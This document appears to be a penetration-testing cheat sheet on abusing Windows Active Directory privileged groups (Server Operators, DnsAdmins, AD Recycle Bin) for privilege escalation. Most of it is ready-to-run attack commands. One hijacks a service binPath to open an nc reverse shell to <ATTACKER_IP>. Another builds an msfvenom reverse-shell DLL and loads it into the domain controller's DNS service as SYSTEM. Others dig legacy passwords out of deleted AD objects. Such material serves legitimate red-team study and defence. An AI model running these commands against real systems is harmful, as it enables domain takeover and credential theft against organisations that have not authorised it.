# Privileged Group Abuses (Windows / AD)

## Server Operators Abuse

Members can start/stop services and modify service `binPath`.

**Requirement**: Member of `Server Operators` group.

```cmd
whoami /groups | findstr "Server Operators"
net group "Server Operators" /domain
```

Exploit:

```cmd
sc.exe config VMTools binPath="C:\Users\<USERNAME>\Documents\nc.exe -e cmd <ATTACKER_IP> 443"
sc.exe stop VMTools
sc.exe start VMTools
```

```bash
rlwrap -cAr nc -nlvp 443
```

---

## DNS Admins Abuse

Members can load a custom DLL into the `dns` service (`ServerLevelPluginDll`), which runs as `SYSTEM` on the Domain Controller.

**Requirement**: Member of `DnsAdmins` group.

> For full C++ DLL plugin builds (`DnsPluginInitialize` / `DnsPluginCleanup`), `mimilib.dll`, WebDAV/local staging, ADIDNS wildcard/`WPAD` poisoning, and Sigma/Splunk/KQL detection, see [DNS Admin & ADIDNS Attacks](../ad/dns-admins.md).

```bash
# 1. Generate malicious DLL
msfvenom -p windows/x64/shell_reverse_tcp LHOST=<ATTACKER_IP> LPORT=443 -f dll -o pwn.dll

# 2. Host via SMB
impacket-smbserver smbFolder $(pwd) -smb2support

# 3. Start listener
rlwrap -cAr nc -nlvp 443
```

Configure DNS to load the DLL and restart the service:

```cmd
dnscmd.exe /config /serverlevelplugindll \\<ATTACKER_IP>\smbFolder\pwn.dll
sc.exe stop dns
sc.exe start dns
```

Cleanup:

```cmd
dnscmd <DC_HOST> /config /serverlevelplugindll 0
sc.exe stop dns
sc.exe start dns
```

---

## AD Recycle Bin Group

Members can enumerate deleted AD objects, which may contain legacy passwords (`cascadeLegacyPwd`, `description`, `info`) or restorable admin accounts.

**Requirement**: Member of `AD Recycle Bin` group or equivalent rights.

```powershell
# Enumerate deleted users
Get-ADObject -Filter {Deleted -eq $true -and ObjectClass -eq "user"} -IncludeDeletedObjects -Properties * |
  Select-Object Name, Description, cascadeLegacyPwd, sAMAccountName

# Restore a deleted user
Restore-ADObject -Identity "CN=<DELETED_ACCOUNT>\0ADEL:<GUID>,CN=Deleted Objects,DC=<DOMAIN>,DC=<TLD>"
```

```bash
# Linux (ldapsearch with LDAP_SHOW_DELETED_OID control)
ldapsearch -x -H ldap://<DC_IP> -D '<USERNAME>@<DOMAIN>' -w '<PASSWORD>' \
  -b 'CN=Deleted Objects,DC=<DOMAIN>,DC=<TLD>' \
  -E '!1.2.840.113556.1.4.417' \
  "(isDeleted=TRUE)" sAMAccountName description cascadeLegacyPwd

# bloodyAD
bloodyAD -u '<USERNAME>' -p '<PASSWORD>' -d '<DOMAIN>' --host <DC_IP> \
  get object "CN=Deleted Objects,DC=<DOMAIN>,DC=<TLD>" --attr *
```
